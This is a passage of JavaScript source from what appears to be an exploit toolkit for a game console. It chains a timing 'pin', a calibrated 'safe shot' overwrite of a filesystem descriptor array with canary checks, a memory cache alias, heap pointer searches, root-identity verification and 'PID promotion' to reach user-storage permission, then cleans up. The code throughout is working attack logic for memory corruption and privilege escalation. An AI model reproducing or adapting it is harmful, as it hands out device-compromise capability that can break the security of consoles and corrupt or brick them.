    const directState = prepareDirectAliasState(ctx.config);

    ctx.directAliasState = directState;
    ctx.addressCopy = buildAddressCopy(ctx, directState);

    await log("Creating the pin before the candidate storage...");

    const pin = await installDirectPin({
        config: ctx.config,
        helpers: ctx.helpers,
        copy: ctx.addressCopy,
        dirtyWriteBuf: directState.dirtyWriteBuf,
        dirtyWritePkt: directState.dirtyWritePkt,
        warmupWaves: 0,
        shouldStop: () => ctx.runControl?.stopRequested === true,
        onPinHandle: pinHandle => {
            directState.pinHandle = pinHandle || 0;
            ctx.handles.pinHandle = directState.pinHandle;
        }
    });

    directState.pinHandle = pin.pinHandle || 0;
    ctx.handles.pinHandle = directState.pinHandle;
    directState.pinFirstWaveQualified = pin.pinFirstWaveQualified === true;
    directState.wavesJoined = pin.wavesJoined;
    directState.wavesStarted = pin.wavesStarted;
    directState.workerStateSafe = pin.workerStateSafe === true;
    ctx.workerStateSafe = pin.workerStateSafe === true;
    /* The measured pin cost, not the configured one, so the attempt line carries geometry. */
    ctx.attemptState.pinCost = pin.diagnostics?.persistentBytes ?? null;
    ctx.attemptState.pinWaves = pin.waves;
    ctx.attemptState.warmupWaves = pin.warmupWaves || 0;
    /* Kept for the regime line: the pool level that enters the copy phase. */
    ctx.attemptState.pinStateAfter = pin.stateAfter || null;

    if (pin.diagnostics?.learned === true &&
        Number.isSafeInteger(pin.diagnostics.persistentBytes) &&
        ctx.runControl) {
        ctx.runControl.pinCostReference = pin.diagnostics.persistentBytes;
    }

    /*
     * Derive the aim from what this attempt measured, unless a plan already decided it. A
     * safe shot's aim comes from the dose, not from the pin cost, so it is never derived
     * again here. A schedule stays authoritative, because a schedule exists to move the aim
     * on purpose; otherwise the measured pin cost plus one payload piece is the distance, and
     * the configured constant is only the fallback.
     */
    const plannedAim = ctx.attemptState.shotRung !== null && ctx.attemptState.shotRung !== undefined;
    const scheduleArmed = !plannedAim &&
        Array.isArray(ctx.config.MARKER_OFFSET_SCHEDULE) &&
        ctx.config.MARKER_OFFSET_SCHEDULE.length > 0;
    const derivedMarker = scheduleArmed || plannedAim ? null
        : deriveMarkerOffset(pin.diagnostics?.persistentBytes, ctx.config.SLOT_SIZE);

    if (derivedMarker !== null) {
        ctx.config.MARKER_OFFSET = derivedMarker;
        ctx.attemptState.markerOffset = derivedMarker;
        ctx.attemptState.markerSource = "derived";
    } else if (plannedAim) {
        ctx.attemptState.markerSource = "planned";
    } else {
        ctx.attemptState.markerSource = scheduleArmed ? "scheduled" : "fallback";
    }

    if (isVerboseLogging()) {
        await verboseLog(formatDirectPinDetails(pin, ctx.config, ctx.attemptState.markerSource));
    }

    const stoppedByUser = ctx.runControl?.stopRequested === true;

    if (stoppedByUser) {
        ctx.attemptState.stoppedByUser = true;
    }

    if (!pin.ok || stoppedByUser) {
        ctx.attemptState.aliasFailureCause = pin.failureReason;
        let stopReason = "The pin did not qualify before the candidate storage (" +
            (pin.failureReason || "pin-not-qualified").replace(/-/g, " ") +
            "); skipping the copy waves.";

        if (stoppedByUser) {
            stopReason = "The user stopped during pin setup; skipping candidate storage and copy waves.";
        }

        await stopWithCleanup(ctx, {
            reason: stopReason,
            workerStateSafe: ctx.workerStateSafe
        });
        return false;
    }

    await logMilestone("Pin qualified before the candidate storage.");
    return true;
}

/**
 * The safe shot plan for this run, resolved once.
 *
 * `off` returns null and every aim stays where the configuration puts it. `safe` builds one rung
 * per run size, drops the rungs whose dose the slot budget cannot launch, and keeps the rest in
 * likelihood order. The rungs are independent by construction, so the plan never compares heaps
 * between attempts; the order only decides which run size is bet on first.
 */
function resolveShotPlan(runControl) {
    if (!runControl) {
        return null;
    }

    if (runControl.shotPlan !== null) {
        return runControl.shotPlan.shots.length ? runControl.shotPlan : null;
    }

    const base = createFspIdentityConfig();

    /*
     * The ladder keeps the dose and climbs the aim, one rung per run size. The composition
     * below turns each aim into the wave's dose and payload length.
     */
    const ladder = {shots: planAimLadder({guardCount: base.LADDER_GUARD_COUNT,
        maxRunPages: base.LADDER_MAX_RUN_PAGES}), unreachable: []};
    const shots = [];
    const overBudget = [];

    for (const shot of ladder.shots) {
        const composition = planShotComposition({guardCount: shot.guardCount, aim: shot.aim});

        if (!composition) {
            overBudget.push(shot.runPages);
            continue;
        }

        shots.push({...shot, ...composition});
    }

    runControl.shotPlan = {shots: shots,
        unreachable: ladder.unreachable.concat(overBudget),
        index: Math.min(Math.max(0, base.LADDER_START_RUNG | 0), shots.length - 1),
        holdAfterHit: base.LADDER_HOLD_AFTER_HIT === true,
        stopAfterHit: base.LADDER_STOP_AFTER_HIT === true,
        hit: false,
        confirmations: Math.max(1, base.LADDER_CONFIRM_SHORTS | 0),
        shorts: 0};

    return shots.length ? runControl.shotPlan : null;
}

/** The rung the current attempt fires, or null when the plan is off or exhausted. */
function currentShot(shotPlan) {
    if (!shotPlan || !Array.isArray(shotPlan.shots)) {
        return null;
    }

    return shotPlan.shots[shotPlan.index] || null;
}

/**
 * Decide what the readback allows next, and name the reason in one line.
 *
 * Only a `short` verdict advances the plan: no primed descriptor moved, so the write stopped
 * below the array, which also proves the run is at least the one this rung targeted. Any other
 * non-hit verdict ends the run, because the next rung aims longer and the array may already be
 * rewritten.
 */
function decideNextShot(runControl, result) {
    const plan = runControl?.shotPlan;

    if (!plan || !plan.shots.length) {
        return null;
    }

    /*
     * The plan decides only on a readback that happened. No readback at all means the copy
     * never installed, which is a step failure the attempt loop already handles: reading it
     * as `unreadable` would stop the run with an array-damage warning the wave does not
     * support.
     */
    if (!result.aliasReadbackState) {
        return null;
    }

    const shot = plan.shots[plan.index];
    const shotLabel = "run " + shot.runPages + " · " + shot.guardCount + " guards · aim 0x" +
        shot.aim.toString(16);
    const verdict = classifyShotVerdict({state: result.aliasReadbackState,
        miss: result.aliasReadbackMiss});

    /*
     * `short` only says the slots the readback primed did not move, and the plan seeds two of ten.
     * A write that landed past them would read exactly the same, so the canary is the second
     * witness: the plan climbs only when both agree the array is untouched. A short readback with
     * a moved canary is a deeper landing, which must stop the ladder, not advance it.
     */
    if (verdict === "short" && hasCanaryDamage(result)) {
        return {action: "abort", message: "Safe shot read back short on run " + shot.runPages +
            ", but the canary moved: the write may have landed past the primed slots. Stopping " +
            "instead of climbing to a longer aim. Reboot the console hard before the next run."};
    }

    const streak = nextShotStreak({shorts: plan.shorts, verdict,
        needed: plan.confirmations === undefined ? 1 : plan.confirmations});

    plan.shorts = streak.shorts;

    /*
     * A hit proves the rung is right, so the streak restarts with it: the next attempt may fire
     * the same aim again without a fresh short.
     */
    if (verdict === "hit") {
        plan.shorts = 0;
        plan.hit = true;

        /*
         * A hit that stops before the address stage ends the run. A full-chain hit whose address
         * stage failed, or whose search found nothing, is replayed instead: both miss downstream
         * of the proven rung.
         */
        if (plan.stopAfterHit === true && result.addressAttempted !== true &&
            result.searchBlind !== true) {
            return {action: "stop", message: "Safe shot hit on " + shotLabel +
                ": the rung is proven, so the run stops here instead of firing the remaining attempts at the same aim."};
        }
    }

    /*
     * A rung that has hit is held through a later short. The hit proves the run size; the
     * short means the layout moved or the attempt was unlucky, and climbing would point the
     * next aim at a longer run than the one the hit proved. Holding keeps the retry on the
     * proven aim instead.
     */
    if (verdict === "short" && plan.holdAfterHit === true && plan.hit === true) {
        return {action: "hold", message: "Safe shot read back short on " + shotLabel +
            ": the rung already hit, so it is held instead of climbing to a longer aim."};
    }

    const decision = advanceShotPlan({shots: plan.shots, index: plan.index, verdict});

    if (decision.action === "advance") {
        if (!streak.confirmed && plan.shorts > 0) {
            return {action: "hold", message: "Safe shot read back short on " + shotLabel +
                " (" + plan.shorts + "/" + (plan.confirmations || 1) + " confirmations): the rung stays until the short repeats, because one attempt is one measurement and the layout can move between them."};
        }

        /*
         * The counter is per rung: the shorts that confirmed this rung say nothing about the rung
         * above, which has to read short twice on its own.
         */
        plan.index = decision.index;
        plan.shorts = 0;
        const next = decision.shot;

        return {action: "advance", message: "Safe shot read back short on " + shotLabel +
            ": the array is intact, so the next attempt targets run " + next.runPages + " with " +
            next.guardCount + " guards at aim 0x" + next.aim.toString(16) + "."};
    }

    if (decision.action === "stop") {
        return {action: "stop", message: "Safe shot read back short on " + shotLabel +
            " and no rung is left: every planned shape missed, so the wave stopped instead of " +
            "aiming longer. State is safe to restart."};
    }

    if (decision.action === "abort") {
        return {action: "abort", message: "Safe shot readback is " + verdict + " on " + shotLabel +
            ": the copy may have entered the descriptor array, so the run stops here instead of " +
            "firing a longer aim. Reboot the console hard (hold power 15 seconds) before the next run."};
    }

    return null;
}

/**
 * Whether the canary saw damage this attempt.
 *
 * The canary is read on every copy wave and is the only witness that survives a write landing
 * beyond the two descriptors the readback compares. Any flip, type change or failed read counts.
 */
function hasCanaryDamage(result) {
    return (Number(result.canaryFlipWaves) > 0) ||
        (Number(result.canaryTypeFlipWaves) > 0) ||
        (Number(result.canaryReadFailWaves) > 0);
}

/** One line naming the rung this attempt fires, and the runs the plan cannot reach. */
function formatShotRung(shot, plan) {
    let text = "Safe shot " + (plan.index + 1) + "/" + plan.shots.length + ": run " +
        shot.runPages + " · " + shot.guardCount + " guards (slots " + shot.guardRoles.join(",") +
        ") · aim 0x" + shot.aim.toString(16) + " · payload 0x" + shot.payloadBytes.toString(16) +
        " · " + shot.fragmentRoles.length + " path pieces";

    if (plan.unreachable.length) {
        text += " · no safe rung for run " + plan.unreachable.join(",") + " at this guard budget";
    }

    return text;
}

/**
 * Marker offset for one attempt, read from the per-attempt schedule. Calibration needs one
 * attempt per candidate offset: an alias hit requires the aim and the array distance to
 * differ by a whole number of 0x90 descriptors, and a 0x600 chunk step is not a multiple
 * of 0x90, so two aim points cannot bracket each other.
 */
function resolveMarkerOffset(config, attemptNumber) {
    const schedule = config.MARKER_OFFSET_SCHEDULE || [];

    if (!schedule.length) {
        return config.MARKER_OFFSET;
    }

    const index = (Math.max(1, attemptNumber || 1) - 1) % schedule.length;
    const candidate = schedule[index];

    return Number.isSafeInteger(candidate) ? candidate : config.MARKER_OFFSET;
}

/**
 * Report what the pin wave measured, not just whether it passed. The cost is the
 * dominant term of the marker offset, and the two window figures say how much slack
 * the race had: a console reporting a different cost or a thin slack is a different
 * target profile, not a different offset.
 */
function formatDirectPinDetails(pin, config, markerSource) {
    const diagnostics = pin.diagnostics || {};
    let text = "Pin: waves=" + pin.pinWaves + " · warmup=" + (pin.warmupWaves || 0) +
        " · arm=" + (config.PIN_PHASE || "base") +
        " · qualified=" + (pin.pinFirstWaveQualified ? "yes" : "no") +
        " · marker=0x" + Number(config.MARKER_OFFSET || 0).toString(16) +
        " (" + (markerSource || "fallback") + ")";

    if (Number.isFinite(diagnostics.persistentBytes)) {
        text += " · cost=" + diagnostics.persistentBytes + "B";

        if (diagnostics.learned === true) {
            text += " (learned; the configured " + diagnostics.priorBytes + "B was a prior)";
        } else if (diagnostics.pending === true) {
            text += " (first sample; the next pin wave has to reproduce it)";
        } else {
            text += " (expected " + diagnostics.expectedBytes + "B)";
        }
    }

    if (Number.isFinite(diagnostics.startOffsetUs) && Number.isFinite(diagnostics.endMarginUs)) {
        text += " · window: canary=" + (diagnostics.windowOk ? "contained" : "not-contained") +
            " (start+" + Math.round(diagnostics.startOffsetUs) +
            "µs, slack+" + Math.round(diagnostics.endMarginUs) + "µs)";
    }

    /*
     * Measured beside the canary, never gated on: the pin window is what a shortened canary
     * would shrink, so the two references have to be compared before either one moves.
     */
    if (diagnostics.bottleneckWindowMeasured) {
        text += " · bottleneck=" + (diagnostics.bottleneckWindowOk ? "contained" : "not-contained") +
            " (start+" + Math.round(diagnostics.bottleneckStartOffsetUs) +
            "µs, slack+" + Math.round(diagnostics.bottleneckEndMarginUs) + "µs)";
    } else {
        text += " · bottleneck=unmeasured";
    }

    /* The heap state that enters the copy phase, taken after the last analysed wave. */
    text += " · state=" + formatHeapCounter(heapCounterAt(pin.stateAfter, 3)) +
        " · c9=" + formatHeapCounter(heapCounterAt(pin.stateAfter, 9));

    if (!pin.ok) {
        text += " · " + (pin.failureReason || "pin-not-qualified");
    }

    return text;
}

/** S14: copy the candidate into the cache alias, then read back through the alias to prove it holds. */
async function installAliasPhase(ctx, aliasSource) {
    const {attemptState, config, helpers, handles} = ctx;

    await logHeapStateBeforeAlias(ctx);

    if (ctx.config.FREEZE_AT !== "start") {
        await applyThreadFreeze(ctx);
    }

    await log("Installing the memory alias...");

    const aliasStartedAt = Date.now();

    ctx.workerStateSafe = false;
    attemptState.candidateCacheRetirementRequired = true;
    attemptState.cacheRetirementVerified = false;
    attemptState.aliasAttempted = true;

    /*
     * Build the copy bag before the alias step, which reads its packet and wave
     * resources from it. Once the waves have run, the copy results are stamped
     * back into that same bag.
     */
    ctx.addressCopy = buildAddressCopy(ctx, aliasSource);

    const alias = await installCacheAlias({
        config,
        helpers,
        copy: ctx.addressCopy,
        waveState: {
            wavesJoined: aliasSource.wavesJoined || 0,
            wavesStarted: aliasSource.wavesStarted || 0,
            workerStateSafe: aliasSource.workerStateSafe === true
        },
        candidateHandle: ctx.candidate.candidateHandle,
        primeHex: ctx.candidate.primeHex,
        controlHex: ctx.candidate.controlHex,
        candidateReadPending: ctx.candidate.candidateReadPending === true,
        candidateReadBuf: ctx.packets?.candidateReadBuf || 0,
        renamePathBuffers: ctx.renamePathBuffers,
        shouldStop: () => ctx.runControl?.stopRequested === true
    });

    const aliasElapsedMs = Date.now() - aliasStartedAt;

    ctx.alias = alias;
    ctx.workerStateSafe = alias?.workerStateSafe === true;

    /* The in-wave read produces the prime bytes after S13, so cleanup has to read them here. */
    if (alias?.primeHex) {
        ctx.candidate.primeHex = alias.primeHex;
    }

    if (Array.isArray(alias?.heldBursts) && alias.heldBursts.length) {
        attemptState.classPageBursts = {bursts: alias.heldBursts, pktBuf: ctx.pktBuf};
    }

    attemptState.aliasStepsCompleted = alias?.copyStepsCompleted || 0;
    attemptState.aliasStepsExpected = alias?.copyStepsExpected || 0;
    attemptState.doseWaves = alias?.doseWaves || 0;
    attemptState.doseFullWaves = alias?.doseFullWaves || 0;
    attemptState.aliasFailureCause = alias?.copyFailureReason || null;
    attemptState.copyWaves = alias?.copyWavesTotal || 0;
    attemptState.canaryFlipWaves = alias?.canaryFlipWaves ?? null;
    attemptState.canaryTypeFlipWaves = alias?.canaryTypeFlipWaves ?? null;
    attemptState.canaryReadFailWaves = alias?.canaryReadFailWaves ?? null;
    attemptState.copyEndState = alias?.copyEndState || null;
    attemptState.attemptWaves = alias?.wavesJoined || 0;
    attemptState.copyGroupDelta = alias?.copyGroupDelta ?? null;
    handles.pinHandle = alias?.pinHandle || handles.pinHandle || 0;
    stampAliasResults(ctx.addressCopy, alias);

    const classPageBurstSummary = formatClassPageBurstSummary(alias?.classPageBurstTarget,
                                                              alias?.classPageBurstsHeld);

    if (classPageBurstSummary) {
        log(classPageBurstSummary).catch(() => {});
    }

    const installResult = formatAliasInstallResult(alias);

    if (installResult) {
        await logMilestone(installResult);
    }

    if (isVerboseLogging()) {
        await verboseLog(formatAliasResult(alias) +
            formatAliasTiming(aliasElapsedMs));
    }

    if (config.FREEZE_THAW_AFTER !== "promotion") {
        await thawThreadFreeze(attemptState, "the copy waves");
    }

    if (alias?.stoppedByUser || ctx.runControl?.stopRequested) {
        attemptState.stoppedByUser = true;
        await stopWithCleanup(ctx, {
            reason: "Stopped by user during memory alias after the current wave; remaining copy steps were skipped.",
            candidateCacheNeedsRetirement:
                Boolean(alias?.candidateCacheNeedsRetirement),
            workerStateSafe: alias?.workerStateSafe === true
        });
        return false;
    }

    if (!await confirmAliasReadback(ctx, alias)) {
        return false;
    }

    if (!alias?.ok || !alias.aliasInstalled) {
        await stopWithCleanup(ctx, {
            reason: "Cache alias installation was incomplete; skipping memory search and address qualification.",
            candidateCacheNeedsRetirement:
                Boolean(alias?.candidateCacheNeedsRetirement),
            workerStateSafe: alias?.workerStateSafe === true
        });
        return false;
    }

    return true;
}

/** S15 to S17: open the release neighbors, snapshot the heap, then look for the pointer changes. */
async function runPointerSearchPhase(ctx) {
    const {config, helpers, handles} = ctx;

    await log("Preparing memory search...");

    const releaseSetup = await prepareReleaseNeighbors({
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        config, copyStepsCompleted: ctx.alias.copyStepsCompleted,
        rootSession: handles.rootSession
    });

    if (!releaseSetup?.ok) {
        await log("Could not prepare memory search.");
        await stopWithCleanup(ctx, {
            reason: "Neighbor storage setup failed; skipping heap and address scans.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    handles.extraStorages = releaseSetup.extraStorages || [];

    if (!releaseSetup.eligible) {
        await log("Memory search is unavailable.");
        await stopWithCleanup(ctx, {
            reason: "Neighbor scan is ineligible; skipping heap snapshot, pointer search, address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    await log("Memory search is ready.");

    if (isVerboseLogging()) {
        await verboseLog(formatReleaseSetupDetails(releaseSetup));
    }

    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterStorages: probeAliasSlotZero(ctx)};
    await log("Capturing a memory snapshot...");

    const baseline = await captureReleaseBaseline({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex, helpers
    });

    if (!baseline?.snapshotOk) {
        await log("Memory snapshot could not be verified.");

        if (isVerboseLogging()) {
            await verboseLog(formatBaselineFailureDetails(baseline));
        }

        await stopWithCleanup(ctx, {
            reason: "The memory snapshot did not pass its readback checks; skipping the memory scan.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    await log("Memory snapshot captured.");
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterCapture: probeAliasSlotZero(ctx)};

    if (isVerboseLogging()) {
        await verboseLog(formatAliasProbeLine(ctx.attemptState.aliasProbe));
    }

    await log("Searching memory for candidates...");

    const release = await releaseNeighborsAndFindPointers({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex,
        extraStorages: releaseSetup.extraStorages,
        baseline, helpers
    });

    handles.extraStorages = release?.extraStorages ||
        releaseSetup.extraStorages || [];

    /*
     * The sweep closes one neighbour per round, so it can evict the descriptor the alias
     * lives in. Retrying the sweep without redoing the copy only works if the alias is still
     * there afterwards, and this is the value that says so.
     */
    ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
        afterSweep: probeAliasSlotZero(ctx)};

    if (isVerboseLogging()) {
        await verboseLog("Alias probe after sweep: " + ctx.attemptState.aliasProbe.afterSweep + ".");
    }

    await logPointerSearchVerdict(release);

    if (!release?.ok) {
        await stopWithCleanup(ctx, {
            reason: "Pointer scan failed; skipping address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    if (!release.pointerCandidates?.length) {
        /*
         * A blind sweep is a hit whose window holds no live FS structure: every close changed
         * nothing, so no later stage can run on it. A re-sweep re-opens a neighbourhood and
         * releases it again (one second, no wave); its yield is expected low because the second
         * batch mostly recycles the first batch's freed blocks, and its log line says whether
         * that recycling is real. Then the replay takes over (ALIAS-48).
         */
        const resweepEligible = Number(config.BLIND_RESWEEP_ATTEMPTS) > 0 &&
            ctx.attemptState.aliasProbe.afterSweep === "aliased";
        const resweep = resweepEligible ? await runBlindResweepPhase(ctx, baseline) : null;

        /*
         * The second sweep closed six more storages, so the probe re-reads the entry that sweep
         * left behind: the success path keeps its record current, and the blind path gates the
         * replay flag on it.
         */
        if (resweep) {
            ctx.attemptState.aliasProbe = {...ctx.attemptState.aliasProbe,
                afterSweep: probeAliasSlotZero(ctx)};

            if (isVerboseLogging()) {
                await verboseLog("Alias probe after sweep: " + ctx.attemptState.aliasProbe.afterSweep + ".");
            }
        }

        if (resweep?.ok && resweep.release?.pointerCandidates?.length) {
            ctx.release = resweep.release;
            return true;
        }

        /*
         * The replay flag is the loop's to read, so the gate lives here. A run whose alias died
         * is an ordinary miss and must not spend a frozen-config replay on it. The header guard
         * keeps a dirty entry on the stop path, where cleanup refuses to retire it and asks for
         * the reboot instead of ever flushing it.
         */
        if (ctx.attemptState.aliasProbe.afterSweep === "aliased" &&
            ctx.addressCopy?.addressHeaderDirty !== true) {
            ctx.attemptState.searchBlind = true;
            ctx.attemptState.addressFailureReason = "no-pointer-candidates";
        }

        await stopWithCleanup(ctx, {
            reason: "No qualified pointer candidates; skipping address qualification and promotion.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.alias.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy.workerStateSafe
        });
        return false;
    }

    ctx.release = release;
    return true;
}

/**
 * One re-run of the release search, on an attempt whose first sweep found nothing.
 *
 * The alias is still installed (the post-sweep probe said so), so this re-uses the sweep
 * machinery against a fresh neighbourhood instead of re-firing the copy waves: open
 * storages, prime them, snapshot through the alias, close them one by one. Every operation
 * is one the first sweep already ran in this state, so no new risk class enters here. The
 * baseline buffers are re-used, because the sweep leaves both pages live and a second
 * 2 MiB pair would double the search's memory for no measurement gain.
 */
async function runBlindResweepPhase(ctx, baseline) {
    const {config, helpers, handles} = ctx;

    await log("The sweep found no candidates; re-sweeping once with a fresh neighbourhood...");

    const releaseSetup = await prepareReleaseNeighbors({
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        config, copyStepsCompleted: ctx.alias.copyStepsCompleted,
        rootSession: handles.rootSession
    });

    if (!releaseSetup?.ok || !releaseSetup.eligible) {
        await log("Re-sweep skipped: the neighbourhood could not be opened (" +
            (releaseSetup?.failureReason || "not eligible") + ").");
        return {ok: false};
    }

    handles.extraStorages = releaseSetup.extraStorages || [];

    const resweepBaseline = await captureReleaseBaseline({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex, helpers,
        reuse: {previousBuffer: baseline.previousBuffer,
            currentBuffer: baseline.currentBuffer}
    });

    if (!resweepBaseline?.snapshotOk) {
        await log("Re-sweep skipped: the snapshot did not pass its readback checks.");
        return {ok: false};
    }

    const release = await releaseNeighborsAndFindPointers({
        config, candidateHandle: handles.candidateHandle,
        primeHex: ctx.candidate.primeHex,
        extraStorages: releaseSetup.extraStorages,
        baseline: resweepBaseline, helpers
    });

    handles.extraStorages = release?.extraStorages ||
        releaseSetup.extraStorages || [];

    await logPointerSearchVerdict(release);

    return {ok: release?.ok === true, release};
}

/** S18 and S19: qualify the address plan, then prove the root identity by reading it back. */
async function qualifyAddressPhase(ctx) {
    const {config, helpers, handles} = ctx;

    /*
     * A hit whose address stage runs: the loop reads these two fields to decide whether the shot
     * proved its geometry but not the address, which is the one miss it replays.
     */
    ctx.attemptState.addressAttempted = true;

    await log("Verifying the memory address...");

    const addressStartedAt = Date.now();

    ctx.workerStateSafe = false;

    const address = await qualifyAddressPlan({
        config, helpers, addressCopy: ctx.addressCopy,
        aliasInstalled: ctx.alias.aliasInstalled,
        candidateHandle: handles.candidateHandle,
        collectTimingProfile: true,
        reportProgress: isVerboseLogging() ? reportAddressProgress : null,
        shouldStop: () => ctx.runControl?.stopRequested === true,
        pointerCandidates: ctx.release.pointerCandidates,
        primeHex: ctx.candidate.primeHex,
        rootSession: handles.rootSession,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle
    });

    const addressElapsedMs = Date.now() - addressStartedAt;
    const readyForPromotion = hasVerifiedAddressPlan(address);

    ctx.address = address;
    ctx.workerStateSafe = address?.addressCopy?.workerStateSafe === true;
    ctx.attemptState.addressQualified = readyForPromotion;
    ctx.attemptState.addressFailureReason = address?.addressFailureReason || null;

    if (readyForPromotion) {
        await log("MEMORY ADDRESS VERIFIED");
    } else {
        await log(createAddressFailureMessage(address));
    }

    for (const message of formatAddressResults(address, addressElapsedMs)) {
        if (isVerboseLogging()) {
            await verboseLog(message);
        }
    }

    handles.domainSession = address.domainSession;
    ctx.addressCopy = address?.addressCopy || ctx.addressCopy;

    if (ctx.runControl?.stopRequested) {
        ctx.attemptState.stoppedByUser = true;
        await stopWithCleanup(ctx, {
            reason: "Stopped by user during address qualification after the current wave; remaining scans were skipped.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.addressCopy?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy?.workerStateSafe === true,
            domainSession: address.domainSession
        });
        return false;
    }

    if (!readyForPromotion) {
        await stopWithCleanup(ctx, {
            reason: "Address or root identity was not fully verified; PID promotion was skipped.",
            candidateCacheNeedsRetirement:
                Boolean(ctx.addressCopy?.candidateCacheNeedsRetirement),
            workerStateSafe: ctx.addressCopy?.workerStateSafe === true,
            domainSession: address.domainSession
        });
        return false;
    }

    return true;
}

/**
 * S20: write the PID fields and prove User storage access. A retained promotion
 * keeps its endpoint open, so this phase takes the light cleanup path and skips
 * the full retirement.
 */
async function promotePidOne(ctx) {
    const {attemptState, config, helpers, handles} = ctx;
    const address = ctx.address;

    await log("Checking access to user storage...");

    ctx.workerStateSafe = false;

    const promotion = await runPromotionStep({
        config, addressPlan: address.addressPlan,
        addressCopy: address.addressCopy,
        addressReadVerified: address.addressReadVerified,
        candidateHandle: handles.candidateHandle,
        domainSession: handles.domainSession,
        helpers, rootStageVerified: address.rootStageVerified,
        verifiedIdentityTargets: address.verifiedIdentityTargets,
        workerStateSafe: address.addressCopy.workerStateSafe
    });

    const outcome = promotion?.promotionOutcome || {};

    ctx.promotion = promotion;
    ctx.workerStateSafe = promotion?.workerStateSafe === true;
    ctx.addressCopy = promotion?.addressCopy || address.addressCopy;
    recordPromotionOutcome(attemptState, promotion);

    await log(formatPromotionPidSummary(outcome, promotion.promotionAttempted));
    await log(formatPromotionUserTestSummary(outcome, promotion.promotionAttempted));
    await logMilestone(createPermissionMessage(attemptState.permissionProven));

    if (isVerboseLogging()) {
        await verboseLog(formatPromotionResult(promotion, address, handles));
    }

    await thawThreadFreeze(attemptState, "the promotion");
    await releaseHeldClassPages(attemptState, "the promotion");

    if (!outcome.promotionRetained) {
        return true;
    }

    await beginCleanupLog(attemptState);
    ctx.cleanupAttempted = true;

    const lightCleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: ctx.scratch.SCRATCH_DIR,
        auxiliaryStorageHandle: handles.auxiliaryStorageHandle,
        candidateCacheNeedsRetirement: false,
        candidateCacheRetired: false,
        prePinGroups: handles.prePinGroups || [],
        pktBuf: ctx.pktBuf,
        retainedEndpointActive: true,
        domainSession: handles.domainSession,
        keepDomainSessionOpen: true,
        extentTriggerHandle: handles.extentTriggerHandle,
        extraStorages: handles.extraStorages,
        pinHandle: handles.pinHandle,
        rootClones: handles.rootClones,
        rootSession: handles.rootSession,
        saveClones: handles.saveClones,
        savedHandle: handles.savedHandle,
        storageHandle: handles.storageHandle,
        temporaryHandle: 0,
        triggerHandle: handles.triggerHandle,
        workerStateSafe: promotion.workerStateSafe
    });

    attemptState.promotionRetained = true;
    attemptState.retainedEndpointActive = true;
    attemptState.workersQuiesced = promotion.workerStateSafe === true;
    attemptState.lightCleanupVerified = Boolean(lightCleanup.cleanupVerified &&
        outcome.contentFsHandleClosed !== false &&
        outcome.contentFsDomainObjectClosed !== false);
    attemptState.workerStateSafe = lightCleanup.workerStateSafe;
    attemptState.primaryCleanupAttempted = lightCleanup.attempted === true;
    attemptState.primaryCommitVerified =
        lightCleanup.commitTransport === 0 && lightCleanup.commitResult === 0;
    attemptState.primaryScratchCleanupVerified =
        lightCleanup.attempted === true &&
        lightCleanup.deleteTransport === 0 && lightCleanup.deleteResult === 0 &&
        lightCleanup.commitTransport === 0 && lightCleanup.commitResult === 0;
    attemptState.primaryHandlesClosed = Boolean(lightCleanup.attempted === true &&
        lightCleanup.handlesClosed === lightCleanup.expectedHandles &&
        (lightCleanup.closeErrors || []).length === 0);

    ctx.workerStateSafe = lightCleanup.workerStateSafe;

    if (isVerboseLogging()) {
        await verboseLog(formatCleanupResult(lightCleanup,
                                             lightCleanup.workerStateSafe));
    }

    return false;
}

/** S21 and S22: retire the candidate cache, close every remaining handle, and record the final verdict. */
async function retireAndRunFinalCleanup(ctx) {
    const {attemptState, handles, helpers} = ctx;
    const promotion = ctx.promotion;

    await beginCleanupLog(attemptState);

    ctx.workerStateSafe = false;
    attemptState.workersQuiesced = false;

    const retired = await retireCandidateCacheAndClose({
        helpers, addressCopy: ctx.addressCopy,
        candidateCacheNeedsRetirement:
            Boolean(attemptState.candidateCacheRetirementRequired ||
            ctx.addressCopy.candidateCacheNeedsRetirement),
        candidateHandle: handles.candidateHandle,
        rootSession: handles.rootSession,
        retireRetainedEndpoint: promotion.retireRetainedEndpoint,
        workerStateSafe: promotion.workerStateSafe
    });

    attemptState.workersQuiesced = retired?.workersQuiesced === true;
    attemptState.retainedEndpointActive =
        Boolean(retired?.addressCopy?.retainedEndpointActive);

    ctx.workerStateSafe = retired?.workerStateSafe === true;
    ctx.addressCopy = retired?.addressCopy || ctx.addressCopy;

    if (isVerboseLogging()) {
        await verboseLog(formatRetirementResult(retired));
    }

    handles.candidateHandle = retired.candidateHandle;
    ctx.cleanupAttempted = true;

    const cleanup = await cleanupScratchAndHandles({
        SCRATCH_DIR: ctx.scratch.SCRATCH_DIR,
        auxiliaryStorageHandle: handles.auxiliaryStorageHandle,
        candidateCacheNeedsRetirement:
            Boolean(attemptState.candidateCacheRetirementRequired ||
            retired.addressCopy.candidateCacheNeedsRetirement),
        candidateCacheRetired: retired.candidateCacheRetired,
